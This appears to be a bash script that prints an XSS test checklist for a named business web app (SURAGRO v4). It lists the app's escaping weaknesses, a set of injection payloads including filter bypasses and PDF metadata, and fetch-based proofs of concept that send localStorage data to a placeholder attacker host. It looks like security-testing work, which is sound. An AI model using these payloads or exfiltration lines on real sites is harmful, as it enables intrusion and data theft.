#!/bin/bash
# ============================================================
# SURAGRO / smcommodities.com — XSS Test Payloads
#
# Since this is a client-side SPA, these payloads are for
# MANUAL testing in the browser. Open the app and paste
# these into every input field.
# ============================================================

cat << 'PAYLOADS'
=============================================================
 XSS TEST PAYLOADS FOR SURAGRO v4
=============================================================

The app uses vanilla JS with innerHTML and a weak esc()
function that only escapes single quotes. The icSafe()
function allows <i class=ic-*></i> through — potential bypass.

TEST THESE IN EVERY INPUT FIELD (contracts, contacts,
invoices, search, etc.):

--- BASIC XSS ---
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><img src=x onerror=alert(1)>
'><script>alert(1)</script>

--- TARGETING innerHTML ---
<div onmouseover=alert('XSS')>hover me</div>
<details open ontoggle=alert('XSS')>
<marquee onstart=alert('XSS')>

--- TARGETING icSafe() BYPASS ---
The function allows <i class=ic-*></i> through.
Try class attribute injection:

<i class=ic-test onload=alert(1)></i>
<i class=ic-test style=background:url(javascript:alert(1))></i>

--- TARGETING esc() WEAKNESS ---
esc() only escapes single quotes. Try double quotes and angle brackets:

"><script>alert(document.domain)</script>
<img src="x" onerror="alert(1)">
Test"><svg/onload=alert(1)>

--- STORED XSS (most dangerous) ---
Enter these as contract numbers, supplier names, or descriptions.
Then navigate away and come back — if it fires, it's stored XSS:

Contract #: <img src=x onerror=alert('stored-xss')>
Supplier:   "><svg onload=alert(localStorage.getItem('suragro15'))>
Description: <details open ontoggle=fetch('https://ATTACKER/steal?d='+btoa(localStorage.getItem('suragro15')))>

--- DATA EXFILTRATION POC ---
If XSS works, this would steal all business data:

<img src=x onerror="fetch('https://ATTACKER.com/log?data='+btoa(localStorage.getItem('suragro15')))">

--- PDF METADATA XSS ---
Create a PDF with these in the Title/Author/Subject metadata fields,
then import it using the app's PDF import feature:

Title: <script>alert('pdf-xss')</script>
Author: "><img src=x onerror=alert(1)>

Use exiftool to inject:
  exiftool -Title='<script>alert("pdf-xss")</script>' test.pdf

=============================================================
PAYLOADS

echo ""
echo "To create a malicious test PDF:"
echo "  1. Create a simple PDF"
echo "  2. exiftool -Title='<script>alert(1)</script>' test.pdf"
echo "  3. Upload it via SURAGRO's PDF import"
echo ""
echo "To test from browser console:"
echo '  // Check what esc() actually escapes:'
echo '  esc("<script>alert(1)</script>")'
echo '  // Should return the string with < > intact (vulnerable)'
echo ""
echo '  // Check icSafe() bypass:'
echo '  icSafe("<i class=ic-test onload=alert(1)></i>")'
